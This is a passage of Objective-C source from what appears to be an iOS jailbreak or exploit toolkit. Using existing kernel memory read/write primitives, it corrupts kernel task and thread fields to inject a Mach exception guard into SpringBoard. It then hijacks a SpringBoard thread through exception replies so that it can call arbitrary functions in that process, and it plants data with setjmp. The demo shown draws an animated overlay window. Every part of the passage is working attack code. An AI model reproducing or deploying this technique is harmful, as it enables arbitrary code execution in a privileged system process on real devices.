        installed = rc_kptr_ok(actionsPtr);
        NSLog(@"[rc] install: actions ptr=%#llx installed=%d", actionsPtr,
              installed);
    }
    return installed;
}

// --- guard injection -------------------------------------------------------

static BOOL rc_inject_guard(uint64_t thread, uint64_t task)
{
    uint64_t q = rc64_safe(task + RC_TASK_EXC_GUARD - 4);
    uint32_t guard = (uint32_t)(q >> 32);
    NSLog(@"[rc] guard: task exc_guard=%#x q=%#llx", guard, q);
    if (!(guard & RC_TASK_EXC_GUARD_MP_DELIVER)) {
        // Set MP_DELIVER with an atomic unsigned-max qword store: adding a
        // bit only increases the value, so no transient zero is needed and
        // the neighbouring 32-bit field is preserved exactly.
        uint64_t nq = q | ((uint64_t)RC_TASK_EXC_GUARD_MP_DELIVER << 32);
        int r = krw_kmax64(task + RC_TASK_EXC_GUARD - 4, nq);
        uint32_t now = rc32_safe(task + RC_TASK_EXC_GUARD);
        NSLog(@"[rc] guard: exc_guard set-deliver r=%d now=%#x", r, now);
        if (r != 0 || !(now & RC_TASK_EXC_GUARD_MP_DELIVER)) return NO;
    }

    uint64_t code = ((uint64_t)RC_GUARD_TYPE_MACH_PORT << 61) |
                    ((uint64_t)RC_GUARD_EXC_NON_FATAL << 32) |
                    0x4141;
    // Fill the guard info first, then arm the AST last.  ast (0x424) is the
    // high half of the qword at 0x420; adding the bit only increases the
    // value, so an atomic max stores it without touching the field at 0x420.
    int wc = krw_kwritebuf(thread + RC_THREAD_EXC_CODE, &code, 8);
    int ws = krw_kwritebuf(thread + RC_THREAD_EXC_SUBCODE, &(uint64_t){0}, 8);
    // os_reason (low32) + exception_type (high32).  The H12 max carrier
    // rejects a value whose high plane is zero (the writebuf os_reason write
    // failed with the gate left at OS_REASON_INVALID, so mach_exception_ast
    // silently dropped the guard).  Write both planes nonzero through the
    // max carrier: os_reason=OS_REASON_GUARD, exception_type=EXC_GUARD, the
    // same pair thread_guard_violation uses.
    uint64_t osType = ((uint64_t)RC_EXC_GUARD_TYPE << 32) |
                      (uint64_t)RC_OS_REASON_GUARD;
    int wo = krw_kmax64(thread + RC_THREAD_EXC_OSREASON, osType);
    NSLog(@"[rc] guard: info w=%d/%d/%d reason=%u type=%u code=%#llx sub=%#llx",
          wc, ws, wo, rc32_safe(thread + RC_THREAD_EXC_OSREASON),
          rc32_safe(thread + RC_THREAD_EXC_OSREASON + 4),
          rc64_safe(thread + RC_THREAD_EXC_CODE),
          rc64_safe(thread + RC_THREAD_EXC_SUBCODE));
    // Set AST_MACH_EXCEPTION on the thread and propagate it to the target
    // CPU's pending mask, mirroring ast_propagate (24B156: thread.machine.
    // cpuDatap at thread+0x1b0, cpu_data.cpu_pending_ast at +0x4c,
    // cpu_data.active_thread at +0x30).  Without the CPU kick a userspace-
    // spinning thread never runs ast_taken, so the guard is never delivered.
    // Atomic unsigned-max on the qword below ast / pending_ast: ORing in the
    // high half only ever increases the value, so the carrier stores it
    // without a transient zero of the neighbouring active/ipc_active bits
    // (a forced zero+max there could make exception_deliver drop the guard).
    uint64_t astQ = rc64_safe(thread + RC_THREAD_AST - 4);
    uint64_t astNq = astQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
    // Atomic unsigned-max qword OR: the astcarrier test proved this lands a
    // high-half-only change (q=0x6003000000 -> 0x106003000000) without a
    // transient zero and without a read-back that races the target's own
    // AST consumption (the exact/writebuf route fails verification there).
    int r = krw_kmax64(thread + RC_THREAD_AST - 4, astNq);
    BOOL kicked = NO;
    uint64_t cpuData = 0, pendQ = 0, pendNq = 0;
    uint32_t pending = 0, pendingNew = 0;
    for (int i = 0; i < 20 && !kicked; i++) {
        cpuData = rc64_safe(thread + RC_CPU_DATA_P);
        if (rc_kptr_ok(cpuData) &&
            rc64_safe(cpuData + RC_CPU_ACTIVE_THREAD) == thread) {
            pendQ = rc64_safe(cpuData + RC_CPU_PENDING_AST - 4);
            pending = (uint32_t)(pendQ >> 32);
            pendingNew = pending | RC_AST_MACH_EXCEPTION;
            pendNq = pendQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
            int pr = krw_kmax64(cpuData + RC_CPU_PENDING_AST - 4, pendNq);
            kicked = (pr == 0);
            break;
        }
        usleep(5000);
    }
    (void)pendingNew;
    // The spinning target can consume the AST (and clear it) between the
    // carrier store and this read-back, so the observed ast is not a success
    // condition.  The exception message on our port is.
    uint32_t ast = rc32_safe(thread + RC_THREAD_AST);
    NSLog(@"[rc] guard: ast=%#x r=%d cpu=%#llx active=%#llx pend=%#x kicked=%d "
          "code=%#llx", ast, r, cpuData,
          rc_kptr_ok(cpuData) ? rc64_safe(cpuData + RC_CPU_ACTIVE_THREAD) : 0,
          pending, kicked, code);
    return r == 0;
}

// --- exception session -----------------------------------------------------

typedef struct {
    mach_port_t exPort;
    uint64_t thread;
    uint64_t tro;
    uint64_t task;
    rc_thread_state64 original;   // state to restore
    BOOL haveOriginal;
    // The exception whose reply we are holding.  Keeping the fault pending
    // and answering it with the *next* call removes the park round-trip:
    // one reply, one fault and one TH_IN_MACH_EXCEPTION clear per call
    // instead of two.
    rc_exception_message pending;
    BOOL havePending;
} rc_session;

static BOOL rc_wait_exception(mach_port_t port, rc_exception_message *exc,
                              int timeoutMs)
{
    memset(exc, 0, sizeof(*exc));
    kern_return_t kr = mach_msg(&exc->Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
        RC_EXCEPTION_MSG_SIZE, port, timeoutMs, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] wait exception kr=%#x (%s)", kr, mach_error_string(kr));
        return NO;
    }
    NSLog(@"[rc] exception type=%u code=%#llx,%#llx pc=%#llx lr=%#llx "
          "sp=%#llx x0=%#llx flags=%#x", exc->exception, exc->codeFirst,
          exc->codeSecond, exc->threadState.__pc, exc->threadState.__lr,
          exc->threadState.__sp, exc->threadState.__x[0],
          exc->threadState.__flags);
    return YES;
}

static void rc_reply(rc_exception_message *exc, rc_thread_state64 *state)
{
    rc_thread_state64 st = *state;
    st.__flags = 0;
    rc_reply_with_state(exc, &st);
}

// Start a session: install actions, inject the guard, and park the target on
// an unmapped PC so every call begins with a pending BAD_ACCESS.  The task is
// passed in explicitly (proc_task of the owning process) so the guard write
// never depends on the thread_ro layout.
static BOOL rc_session_start(rc_session *s, uint64_t thread, uint64_t tro,
                             uint64_t task)
{
    memset(s, 0, sizeof(*s));
    s->thread = thread;
    s->tro = tro;
    s->task = task;
    // Platform tasks (SpringBoard) enforce PAC on exception-reply state.
    // Disable user JOP on the target thread first: this is safe to attempt
    // before any exception is armed, and on failure we abort with the target
    // untouched instead of delivering a guard we cannot answer.
    if (!rc_target_disable_user_jop(thread)) {
        NSLog(@"[rc] session: target JOP disable failed; aborting before guard");
        return NO;
    }
    s->exPort = rc_create_exception_port();
    if (!s->exPort) return NO;
    if (!rc_install_actions(thread, tro, s->exPort)) return NO;

    uint64_t troTask = rc64_safe(tro + RC_TRO_TASK);
    uint64_t arr = rc64_safe(tro + RC_TRO_EXC_ACTIONS);
    NSLog(@"[rc] session: task=%#llx tro_task@0x28=%#llx actions=%#llx", task,
          troTask, arr);
    if (rc_kptr_ok(arr)) {
        for (int ty = 0; ty < 2; ty++) {
            int t = ty == 0 ? RC_EXC_BAD_ACCESS_TYPE : RC_EXC_GUARD_TYPE;
            uint64_t ea = arr + RC_EA_STRIDE * t;
            uint64_t portRaw = rc64_safe(ea + RC_EA_PORT);
            NSLog(@"[rc] session: action[%d] port=%#llx flavor=%u behavior=%#x "
                  "priv=%u hard=%u", t, rc_unpac_ptr(portRaw),
                  rc32_safe(ea + RC_EA_FLAVOR), rc32_safe(ea + RC_EA_BEHAVIOR),
                  rc32_safe(ea + 0x10), rc32_safe(ea + 0x14));
        }
    }
    if (!task) return NO;
    if (!rc_inject_guard(thread, task)) return NO;

    rc_exception_message exc;
    // The AST fires on the thread's next return to userspace.
    if (!rc_wait_exception(s->exPort, &exc, 10000)) return NO;
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        NSLog(@"[rc] session: unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    // Hold this guard: the thread stays blocked in exception_deliver until
    // the first call answers it directly.  This is the same wait as a park,
    // without the extra fault/reply pair (and its exact-zero clear).
    s->pending = exc;
    s->havePending = YES;
    NSLog(@"[rc] session: ready (guard held), original pc=%#llx sp=%#llx",
          s->original.__pc, s->original.__sp);
    return YES;
}

// Re-arm the session after a stop(): the exception action installed by
// rc_session_start still points at s->exPort, so only the guard is injected
// again.  This lets a watchdog-monitored main thread return to its run loop
// and check in between batches of remote calls; without it, watchdogd kills
// SpringBoard after 60 seconds without a checkin.
static BOOL rc_session_resume(rc_session *s)
{
    if (!s->exPort || !s->thread || !s->task || s->havePending) return NO;
    if (!rc_inject_guard(s->thread, s->task)) return NO;
    rc_exception_message exc;
    if (!rc_wait_exception(s->exPort, &exc, 10000)) return NO;
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        NSLog(@"[rc] session: resume unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    s->pending = exc;
    s->havePending = YES;
    NSLog(@"[rc] session: resumed (guard held), original pc=%#llx sp=%#llx",
          s->original.__pc, s->original.__sp);
    return YES;
}

// One remote call.  Consumes the parked fault, runs fn with up to 8 args,
// captures the return value and re-parks the thread.
// Core remote call.  data19, when given, overwrites x19..x28 in the reply
// state; setjmp(env) stores exactly those registers at env+0x00..0x47 (the
// x19..x28 slots are stored raw), which is how short argument data (UTF-8
// keys, image names) is planted in the target without any memory-write
// primitive.
static uint64_t rc_session_call_core(rc_session *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs)
{
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return 0;
        s->havePending = YES;
    }
    rc_exception_message exc = s->pending;
    s->havePending = NO;
    rc_thread_state64 st = exc.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args[i];
    for (int i = 0; i < ndata && i < 10; i++) st.__x[19 + i] = data19[i];
    st.__pc = fn;
    st.__lr = RC_FAKE_LR;
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        NSLog(@"[rc] call: cannot clear TH_IN_MACH_EXCEPTION; aborting call");
        return 0;
    }
    rc_reply(&exc, &st);

    rc_exception_message exc2;
    if (!rc_wait_exception(s->exPort, &exc2, timeoutMs)) return 0;
    s->pending = exc2;
    s->havePending = YES;
    uint64_t ret = exc2.threadState.__x[0];
    BOOL clean = ((exc2.threadState.__pc & 0xFFFFFFFFFFULL) == RC_FAKE_LR);
    NSLog(@"[rc] call: fn=%#llx ret=%#llx pc=%#llx%s", fn, ret,
          exc2.threadState.__pc, clean ? "" : " (unexpected fault)");
    return ret;
}

static uint64_t rc_session_call(rc_session *s, uint64_t fn, const uint64_t *args,
                                int nargs, int timeoutMs)
{
    return rc_session_call_core(s, fn, args, nargs, NULL, 0, timeoutMs);
}

static uint64_t rc_session_call_data(rc_session *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs)
{
    return rc_session_call_core(s, fn, args, nargs, data19, ndata, timeoutMs);
}

// Restore the thread's original state (consumes the pending parked fault).
// The state is passed back verbatim, flags included: the delivered flags
// carry the kernel-signing/user-diversifier bits that make the real PC/LR
// (in particular a possible IB-signed LR) round-trip correctly.
static void rc_session_stop(rc_session *s, int timeoutMs)
{
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return;
        s->havePending = YES;
    }
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        NSLog(@"[rc] session: cannot clear TH_IN_MACH_EXCEPTION; not restoring");
        return;
    }
    rc_reply_with_state(&s->pending, &s->original);
    s->havePending = NO;
    NSLog(@"[rc] session: restored pc=%#llx flags=%#x", s->original.__pc,
          s->original.__flags);
}

// --- remote memory + SpringBoard UI demo -----------------------------------

static uint64_t g_rcMsgSend;
#define RC_CLASS_CACHE 16
static uint64_t g_rcClassCache[RC_CLASS_CACHE];
static const char *g_rcClassNames[RC_CLASS_CACHE];
static int g_rcClassCount;

static uint64_t rc_nsclass(const char *name)
{
    extern Class objc_getClass(const char *);
    static int loaded;
    if (!loaded) {
        dlopen("/System/Library/Frameworks/Foundation.framework/Foundation",
               RTLD_NOW);
        dlopen("/System/Library/Frameworks/UIKit.framework/UIKit", RTLD_NOW);
        dlopen("/System/Library/Frameworks/QuartzCore.framework/QuartzCore",
               RTLD_NOW);
        loaded = 1;
    }
    for (int i = 0; i < g_rcClassCount; i++) {
        if (!strcmp(g_rcClassNames[i], name)) return g_rcClassCache[i];
    }
    uint64_t c = (uint64_t)(uintptr_t)objc_getClass(name);
    NSLog(@"[rc] class %s = %#llx", name, c);
    if (c && g_rcClassCount < RC_CLASS_CACHE) {
        g_rcClassCache[g_rcClassCount] = c;
        g_rcClassNames[g_rcClassCount] = name;
        g_rcClassCount++;
    }
    return c;
}

static uint64_t rc_sell(const char *name)
{
    extern SEL sel_registerName(const char *);
    union { SEL selector; uintptr_t raw; } value = {
        .selector = sel_registerName(name),
    };
    return value.raw;
}

// objc_msgSend(receiver, selector, arg1..arg4) in the target process.
static uint64_t rc_msg(rc_session *s, uint64_t recv, const char *sel,
                       int nargs, uint64_t a1, uint64_t a2, uint64_t a3,
                       uint64_t a4)
{
    uint64_t args[8] = { recv, rc_sell(sel), a1, a2, a3, a4, 0, 0 };
    uint64_t r = rc_session_call(s, g_rcMsgSend, args, 2 + nargs, 8000);
    NSLog(@"[rc] msg %s -> %#llx (nargs=%d)", sel, r, nargs);
    return r;
}

// --- SpringBoard overlay demo ----------------------------------------------
//
// Argument data is planted with setjmp(): the exception reply controls
// x19..x28, and setjmp stores exactly those registers raw at env+0x00..0x47,
// so each setjmp call writes 80 controlled bytes into the target.  Double
// arguments (CGFloat / CFTimeInterval) are produced by difftime(), whose
// return value stays in d0 across the exception round trip.

#define RC_SPILL_BYTES   80
#define RC_SPILL_STRIDE  0x50
#define RC_TABLE_MAX     0x140
#define RC_PHASE_PAUSE_US (12 * 1000 * 1000ULL)

// kern.bootsessionuuid is withheld from third-party apps on this build, so the
// cache boot key uses the exact kern.boottime tuple instead.
static NSString *rc_boot_uuid(void)
{
    static NSString *uuid;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        struct timeval bt = {0};
        size_t size = sizeof(bt);
        if (sysctlbyname("kern.boottime", &bt, &size, NULL, 0) == 0 &&
            bt.tv_sec > 0) {
            uuid = [NSString stringWithFormat:@"bt-%lld-%06d",
                (long long)bt.tv_sec, (int)bt.tv_usec];
        }
        if (!uuid.length) uuid = @"";
    });
    return uuid;
}

static NSString *rc_sb_cache_path(void)
{
    return [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/sb_proc.plist"];
}

// SpringBoard's pid from the live kern.proc.all list.  -1 when unavailable
// (sandbox) so the caller falls back to a list walk instead of trusting a
// cached kernel pointer.
static int32_t rc_live_pid_by_name(const char *name)
{
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) != 0 || len == 0 ||
        len > 4 * 1024 * 1024) {
        return -1;
    }
    void *buf = malloc(len);
    if (!buf) return -1;
    if (sysctl(mib, 4, buf, &len, NULL, 0) != 0) {
        free(buf);
        return -1;
    }
    int32_t found = -1;
    size_t count = len / sizeof(struct kinfo_proc);
    struct kinfo_proc *kp = (struct kinfo_proc *)buf;
    for (size_t i = 0; i < count; i++) {
        if (strncmp(kp[i].kp_proc.p_comm, name, 16) == 0) {
            found = kp[i].kp_proc.p_pid;
            break;
        }
    }
    free(buf);
    return found;
}

// A cached proc/task/thread tree is only safe to touch while it belongs to the
// live SpringBoard.  After a respawn (respring) the old proc structs are freed;
// the slab can be reclaimed and unmapped, and a bulk read aimed at one of those
// addresses panics the kernel in host_statistics64 (observed 23:18,
// far 0xffffffe4e00cc790).  The p_comm check cannot see this because freed
// memory often still spells the old name, so require a live pid identity match
// and perform NO kernel read on the cache path.
static uint64_t rc_cached_sb_proc(void)
{
    NSDictionary *cache =
        [NSDictionary dictionaryWithContentsOfFile:rc_sb_cache_path()];
    if (![cache[@"boot"] isEqualToString:rc_boot_uuid()]) return 0;
    uint64_t proc = [cache[@"proc"] unsignedLongLongValue];
    int32_t cachedPid = [cache[@"pid"] intValue];
    if (!rc_kptr_ok(proc) || cachedPid <= 0) return 0;
    int32_t livePid = rc_live_pid_by_name("SpringBoard");
    if (livePid <= 0 || livePid != cachedPid) return 0;
    return proc;
}

static void rc_store_sb_proc(uint64_t proc, int32_t pid)
{
    if (!rc_kptr_ok(proc) || pid <= 0) return;
    NSDictionary *cache = @{ @"boot": rc_boot_uuid(), @"proc": @(proc),
                             @"pid": @(pid) };
    [cache writeToFile:rc_sb_cache_path() atomically:YES];
}

int rc_run(void (^progress)(NSInteger stage))
{
    int ok = 0;
    NSLog(@"[rc] demo start");
    jbinfo_initialize_boot_constants();
    if (progress) progress(0);

    uint64_t proc = rc_cached_sb_proc();
    BOOL fromCache = proc != 0;
    if (proc) {
        NSLog(@"[rc] demo: SpringBoard proc from cache=%#llx", proc);
    } else {
        proc = rc_proc_by_name("SpringBoard");
    }
    if (!proc) {
        NSLog(@"[rc] demo: SpringBoard not found");
        return -1;
    }
    // A cached proc can outlive the SpringBoard it pointed at (respring in the
    // same boot leaves a freed struct with the old name).  The cache path is
    // pid-validated; this is the second guard for a mid-boot respawn race: if
    // the address no longer yields a valid thread/tro, drop the cache and walk.
    uint64_t task = 0, thread = 0, tro = 0;
    uint32_t pid = 0;
    int n = 0;
    for (int attempt = 0; attempt < 2; attempt++) {
        task = proc_task(proc);
        pid = rc32_safe(proc +
            (koffsetof(proc, pid) ? koffsetof(proc, pid) : 0x60));
        uint64_t threads[16];
        n = rc_task_threads2(task, threads, 16);
        thread = n > 0 ? threads[0] : 0;
        tro = thread ? rc_tro_of(thread) : 0;
        NSLog(@"[rc] demo: proc=%#llx task=%#llx pid=%u threads=%d tro=%#llx",
              proc, task, pid, n, tro);
        if (n >= 1 && tro) {
            rc_store_sb_proc(proc, (int32_t)pid);
            break;
        }
        if (!fromCache) break;
        NSLog(@"[rc] demo: cached SpringBoard proc is stale; walking allproc");
        [[NSFileManager defaultManager] removeItemAtPath:rc_sb_cache_path()
                                                   error:NULL];
        fromCache = NO;
        proc = rc_proc_by_name("SpringBoard");
        if (!proc) {
            NSLog(@"[rc] demo: SpringBoard not found after cache drop");
            return -1;
        }
    }
    if (n < 1 || !tro) return -1;

    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "difftime");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    NSLog(@"[rc] demo: setjmp=%#llx difftime=%#llx atof=%#llx", setjmpFn,
          difftimeFn, atofFn);
    if (!g_rcMsgSend || !mallocFn || !memsetFn || !setjmpFn || !difftimeFn ||
        !atofFn) {
        return -1;
    }

    // Shared-cache constants/classes.  The linear timing function name is a
    // CFString object in the shared cache, valid in the target too.
    void *linearSym = dlsym(RTLD_DEFAULT, "kCAMediaTimingFunctionLinear");
    uint64_t linearName = linearSym ? *(uint64_t *)linearSym : 0;

    uint64_t appCls = rc_nsclass("UIApplication");
    uint64_t winCls = rc_nsclass("UIWindow");
    uint64_t imgCls = rc_nsclass("UIImage");
    uint64_t ivCls = rc_nsclass("UIImageView");
    uint64_t cfgCls = rc_nsclass("UIImageSymbolConfiguration");
    uint64_t strCls = rc_nsclass("NSString");
    uint64_t numCls = rc_nsclass("NSNumber");
    uint64_t animCls = rc_nsclass("CABasicAnimation");
    uint64_t timingCls = rc_nsclass("CAMediaTimingFunction");
    if (!appCls || !winCls || !imgCls || !ivCls || !strCls || !numCls ||
        !animCls) {
        NSLog(@"[rc] demo: class resolution failed");
        return -1;
    }

    // String table: the @2x logo's absolute path plus animation keys.
    NSString *imgPath =
        [[NSBundle mainBundle] pathForResource:@"revealer_squircle"
                                        ofType:@"png"];
    if (!imgPath.length) {
        NSLog(@"[rc] demo: revealer_squircle.png missing from the app bundle");
        return -1;
    }
    char table[RC_TABLE_MAX] = {0};
    size_t len = 0;
    const char *path = imgPath.fileSystemRepresentation;
    size_t pathLen = strlen(path) + 1;
    if (pathLen >= RC_TABLE_MAX) return -1;
    memcpy(table, path, pathLen);
    len = pathLen;
    size_t offKeyX = len;
    strcpy(table + len, "position.x"); len += sizeof("position.x");
    size_t offKeyY = len;
    strcpy(table + len, "position.y"); len += sizeof("position.y");
    size_t offKeyBX = len;
    strcpy(table + len, "x"); len += sizeof("x");
    size_t offKeyBY = len;
    strcpy(table + len, "y"); len += sizeof("y");
    size_t offDurX = len;
    strcpy(table + len, "2.4"); len += sizeof("2.4");
    size_t offDurY = len;
    strcpy(table + len, "3.2"); len += sizeof("3.2");
    size_t offStar = len;
    strcpy(table + len, "star.fill"); len += sizeof("star.fill");
    if (len > RC_TABLE_MAX) return -1;
    int spills = (int)((len + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
    NSLog(@"[rc] demo: table=%zu bytes spills=%d path=%s", len, spills, path);

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) {
        NSLog(@"[rc] demo: session start failed");
        return -1;
    }
    if (progress) progress(1);

    // ---- phase 1: scratch buffer, planted strings, overlay window ----
    uint64_t buf = rc_session_call(&s, mallocFn, (uint64_t[]){0x400}, 1, 8000);
    NSLog(@"[rc] demo: remote buf=%#llx", buf);
    if (!buf) goto out;
    rc_session_call(&s, memsetFn, (uint64_t[]){buf, 0, 0x400}, 3, 8000);
    for (int i = 0; i < spills; i++) {
        uint64_t data[10] = {0};
        size_t chunk = len - (size_t)i * RC_SPILL_BYTES;
        if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
        memcpy(data, table + (size_t)i * RC_SPILL_BYTES, chunk);
        rc_session_call_data(&s, setjmpFn,
            (uint64_t[]){buf + (uint64_t)i * RC_SPILL_STRIDE}, 1, data, 10,
            8000);
    }

    uint64_t app = rc_msg(&s, appCls, "sharedApplication", 0, 0, 0, 0, 0);
    uint64_t wins = rc_msg(&s, app, "windows", 0, 0, 0, 0, 0);
    uint64_t host = rc_msg(&s, wins, "firstObject", 0, 0, 0, 0, 0);
    uint64_t scene = host ? rc_msg(&s, host, "windowScene", 0, 0, 0, 0, 0) : 0;
    NSLog(@"[rc] demo: app=%#llx windows=%#llx host=%#llx scene=%#llx", app,
          wins, host, scene);
    if (!scene) goto out;
    uint64_t win = rc_msg(&s, winCls, "alloc", 0, 0, 0, 0, 0);
    win = rc_msg(&s, win, "initWithWindowScene:", 1, scene, 0, 0, 0);
    if (!win) goto out;
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000, 0}, 2, 8000);
    rc_msg(&s, win, "setWindowLevel:", 0, 0, 0, 0, 0);
    rc_msg(&s, win, "setUserInteractionEnabled:", 1, 0, 0, 0, 0);
    NSLog(@"[rc] demo: phase 1 done, restoring for run-loop checkin");
    rc_session_stop(&s, 8000);
    usleep(RC_PHASE_PAUSE_US);
    if (!rc_session_resume(&s)) goto out;
    if (progress) progress(2);

    // ---- phase 2: image view ----
    uint64_t pathStr = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                              buf, 0, 0, 0);
    uint64_t img = pathStr ?
        rc_msg(&s, imgCls, "imageWithContentsOfFile:", 1, pathStr, 0, 0, 0) : 0;
    if (!img) {
        // Sandbox could not read the bundle: fall back to an SF Symbol so the
        // demo still proves the chain end to end.
        uint64_t sfName = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                                 buf + offStar, 0, 0, 0);
        uint64_t symCfg = 0;
        if (cfgCls) {
            rc_session_call(&s, difftimeFn, (uint64_t[]){100, 0}, 2, 8000);
            symCfg = rc_msg(&s, cfgCls, "configurationWithPointSize:", 0,
                            0, 0, 0, 0);
        }
        img = symCfg ?
            rc_msg(&s, imgCls, "systemImageNamed:withConfiguration:", 2,
                   sfName, symCfg, 0, 0) :
            rc_msg(&s, imgCls, "systemImageNamed:", 1, sfName, 0, 0, 0);
    }
    NSLog(@"[rc] demo: path=%#llx img=%#llx", pathStr, img);
    if (!img) goto out;
    // The bundled PNG is 200x200 pixels: load it as a 2x image so the view
    // is 100x100 points and the sprite is crisp on a 2x display.
    if (imgCls) {
        uint64_t cg = rc_msg(&s, img, "CGImage", 0, 0, 0, 0, 0);
        if (cg) {
            rc_session_call(&s, difftimeFn, (uint64_t[]){2, 0}, 2, 8000);
            uint64_t scaled = rc_msg(&s, imgCls,
                "imageWithCGImage:scale:orientation:", 2, cg, 0, 0, 0);
            NSLog(@"[rc] demo: cg=%#llx scaled=%#llx", cg, scaled);
            if (scaled) img = scaled;
        }
    }
    uint64_t iv = rc_msg(&s, ivCls, "alloc", 0, 0, 0, 0, 0);
    iv = rc_msg(&s, iv, "initWithImage:", 1, img, 0, 0, 0);
    if (!iv) goto out;
    rc_msg(&s, win, "addSubview:", 1, iv, 0, 0, 0);
    uint64_t layer = rc_msg(&s, iv, "layer", 0, 0, 0, 0, 0);
    uint64_t keyX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           buf + offKeyX, 0, 0, 0);
    uint64_t keyY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                           buf + offKeyY, 0, 0, 0);
    uint64_t animX = keyX ? rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                                   keyX, 0, 0, 0) : 0;
    uint64_t n50 = rc_msg(&s, numCls, "numberWithInt:", 1, 50, 0, 0, 0);
    if (animX && n50) rc_msg(&s, animX, "setFromValue:", 1, n50, 0, 0, 0);
    uint64_t n325 = rc_msg(&s, numCls, "numberWithInt:", 1, 325, 0, 0, 0);
    NSLog(@"[rc] demo: phase 2 done, restoring for run-loop checkin");
    rc_session_stop(&s, 8000);
    usleep(RC_PHASE_PAUSE_US);
    if (!rc_session_resume(&s)) goto out;
    if (progress) progress(3);

    // ---- phase 3: configure, add, and reveal both bounces in one commit ----
    if (animX && n325) rc_msg(&s, animX, "setToValue:", 1, n325, 0, 0, 0);
    rc_session_call(&s, atofFn, (uint64_t[]){buf + offDurX}, 1, 8000);
    if (animX) rc_msg(&s, animX, "setDuration:", 0, 0, 0, 0, 0);
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
    if (animX) rc_msg(&s, animX, "setRepeatDuration:", 0, 0, 0, 0, 0);
    if (animX) rc_msg(&s, animX, "setAutoreverses:", 1, 1, 0, 0, 0);
    uint64_t timing = 0;
    if (timingCls && linearName) {
        timing = rc_msg(&s, timingCls, "functionWithName:", 1, linearName,
                        0, 0, 0);
    }
    if (animX && timing) {
        rc_msg(&s, animX, "setTimingFunction:", 1, timing, 0, 0, 0);
    }
    uint64_t keyBX = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            buf + offKeyBX, 0, 0, 0);
    // The horizontal animation is added in this final phase, in the same
    // transaction that makes the window visible.  An animation committed
    // while the window is still hidden is dropped by the target's repeated
    // run-loop restores (device-observed: a hidden-commit X animation never
    // ran, while the Y animation added together with setHidden: did).
    uint64_t animY = keyY ? rc_msg(&s, animCls, "animationWithKeyPath:", 1,
                                   keyY, 0, 0, 0) : 0;
    if (animY && n50) rc_msg(&s, animY, "setFromValue:", 1, n50, 0, 0, 0);
    uint64_t n617 = rc_msg(&s, numCls, "numberWithInt:", 1, 617, 0, 0, 0);
    if (animY && n617) rc_msg(&s, animY, "setToValue:", 1, n617, 0, 0, 0);
    rc_session_call(&s, atofFn, (uint64_t[]){buf + offDurY}, 1, 8000);
    if (animY) rc_msg(&s, animY, "setDuration:", 0, 0, 0, 0, 0);
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000000, 0}, 2, 8000);
    if (animY) rc_msg(&s, animY, "setRepeatDuration:", 0, 0, 0, 0, 0);
    if (animY) rc_msg(&s, animY, "setAutoreverses:", 1, 1, 0, 0, 0);
    if (animY && timing) {
        rc_msg(&s, animY, "setTimingFunction:", 1, timing, 0, 0, 0);
    }
    uint64_t keyBY = rc_msg(&s, strCls, "stringWithUTF8String:", 1,
                            buf + offKeyBY, 0, 0, 0);
    if (layer && animX && keyBX) {
        rc_msg(&s, layer, "addAnimation:forKey:", 2, animX, keyBX, 0, 0);
    }
    if (layer && animY && keyBY) {
        rc_msg(&s, layer, "addAnimation:forKey:", 2, animY, keyBY, 0, 0);
    }
    rc_msg(&s, win, "setHidden:", 1, 0, 0, 0, 0);
    ok = 1;
    NSLog(@"[rc] demo: overlay installed win=%#llx iv=%#llx", win, iv);

out:
    if (s.exPort) {
        if (s.havePending) rc_session_stop(&s, 8000);
        mach_port_destruct(mach_task_self(), s.exPort, 0, 0);
    }
    NSLog(@"[rc] demo done ok=%d", ok);
    return ok ? 0 : -1;
}
